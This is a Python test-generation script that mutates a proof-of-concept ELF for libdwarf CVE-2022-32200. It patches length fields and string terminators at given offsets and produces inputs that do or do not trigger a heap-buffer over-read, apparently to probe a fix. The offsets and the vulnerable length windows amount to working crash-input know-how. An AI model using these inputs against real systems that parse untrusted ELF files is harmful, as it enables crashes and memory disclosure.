#!/usr/bin/env python3
"""Generate libdwarf.cve-2022-32200 probe input files from the dataset PoC.

Usage: python3 pubnames_len_gen.py POC OUTDIR

POC is the dataset PoC (an ARM32 ELF with a .debug_pubnames and a
.debug_pubtypes section).  OUTDIR receives one ELF per case and a
cases.list file naming them.

The probe varies the per-CU length field of the last compilation unit of
a pubnames-like section, and the terminating byte of its last entry
string, keeping the ELF byte length fixed so the section-header sizes stay
valid.  The invariant under test: the per-CU scan end
pu_pub_entries_end_ptr = (cu_start + length_size) + length must not exceed
the real section end; when it does and the last entry string has no NUL
before the real section end, _dwarf_check_string_valid reads off the end
of the section buffer (the reported heap-buffer-over-read).

Offsets in the dataset PoC (verified against readelf -S / -x):
  .debug_pubtypes section data at file 0x2f89, size 59 (0x3b).
    CU2 starts at section offset 40; its length field is at file 0x2fb1.
    Its last entry string byte "U" (0x55) is at section offset 58,
    file 0x2fc3; section_end is section offset 59.
    pubtypes CU2 localend = 44 + L (section-relative); > 59 breaks it.
  .debug_pubnames section data at file 0x1df8, size 67 (0x43).
    CU2 starts at section offset 32; its length field is at file 0x1e18.
    Its last entry string "__fixunsdfdi\\0" occupies section offsets
    50..62 (NUL at 62); section_end is section offset 67.
    pubnames CU2 localend = 36 + L (section-relative); > 67 breaks it.

The cases are generated, not taken from a dataset or a test suite.
"""
import struct
import sys
from pathlib import Path

PT_LEN = 0x2fb1   # pubtypes CU2 length field (4-byte LE)
PT_TAIL = 0x2fc3  # pubtypes CU2 last string byte ("U")
PN_LEN = 0x1e18   # pubnames CU2 length field (4-byte LE)
PN_TAIL0 = 0x1e36  # pubnames CU2 last string NUL (section offset 62)
PN_TAIL_END = 0x1e3b  # section offset 67

# each case: name -> list of (offset, bytes) edits applied to a PoC copy.
# pt_* vary pubtypes CU2 only (pubnames stays valid).
# pn_* first make pubtypes benign (CU2 length 15, localend==section_end,
# no over-read) then vary pubnames CU2 (the sibling caller / section).
#
# Revised 2026-11-29 after the first run (scripts/pubnames_len_predictions_run1.tsv,
# logs/libdwarf.cve-2022-32200/variants_run1): the first run showed the base
# already rejects length > section_length through READ_AREA_LENGTH_CK
# (DW_DLE_HEADER_LEN_BIGGER_THAN_SECSIZE, dwarf_util.h:306), so lengths such
# as 100 and 1000 never reach the string scan.  The real defect is narrower:
# a non-first CU whose length fits the section size (length <= section_length)
# but whose per-CU end localend = pubnames_like_ptr + length still exceeds
# section_end.  The pubtypes CU2 window is length 16..59; the pubnames CU2
# window is 32..67.  The case set below adds the guard boundary (pt_L59/pt_L60,
# pn_L200) and fixes the pubnames crash case to a length inside the window.
PT_BENIGN = (PT_LEN, struct.pack("<I", 15))


def u32(v):
    return struct.pack("<I", v)


CASES = {
    # pt: neighbouring lengths. localend = 44 + L; section_length = 59.
    # invariant holds while localend <= 59 (L <= 15); base over-reads while
    # 16 <= L <= 59 (localend past section, still within section_length);
    # L >= 60 is caught by the pre-existing length > section_length guard.
    "pt_L0":       [(PT_LEN, u32(0))],
    "pt_L10":      [(PT_LEN, u32(10))],
    "pt_L14":      [(PT_LEN, u32(14))],
    "pt_L15":      [(PT_LEN, u32(15))],    # localend==59 boundary, holds
    "pt_L16":      [(PT_LEN, u32(16))],    # localend==60, first break
    "pt_L20":      [(PT_LEN, u32(20))],
    "pt_L49_poc":  [],                      # unmodified PoC (length 49)
    "pt_L59":      [(PT_LEN, u32(59))],    # length==section_length, localend 103
    "pt_L60":      [(PT_LEN, u32(60))],    # length>section_length, pre-existing guard
    "pt_L1000":    [(PT_LEN, u32(1000))],  # far past, pre-existing guard
    # masked: length in window (49) but last string terminated at offset 58
    "pt_L49_term": [(PT_TAIL, b"\x00")],
    # pn: sibling section through the same function (pubtypes neutralised).
    # localend = 36 + L; section_length = 67; window 32..67.
    "pn_valid":    [PT_BENIGN],             # pubnames unchanged (length 31, localend 67)
    "pn_L50":      [PT_BENIGN, (PN_LEN, u32(50)),
                    (PN_TAIL0, b"\x55" * (PN_TAIL_END - PN_TAIL0))],  # window, unterminated
    "pn_L36_term": [PT_BENIGN, (PN_LEN, u32(36))],  # localend 72, tail terminated (masked)
    "pn_L200":     [PT_BENIGN, (PN_LEN, u32(200))],  # length>section_length, pre-existing guard
}


def main():
    poc, outdir = Path(sys.argv[1]), Path(sys.argv[2])
    outdir.mkdir(parents=True, exist_ok=True)
    base = bytearray(poc.read_bytes())
    names = []
    for name, edits in CASES.items():
        buf = bytearray(base)
        for off, data in edits:
            buf[off:off + len(data)] = data
        out = outdir / name
        out.write_bytes(buf)
        names.append(name)
    (outdir / "cases.list").write_text("\n".join(names) + "\n")
    print(f"wrote {len(names)} cases to {outdir}")


if __name__ == "__main__":
    main()
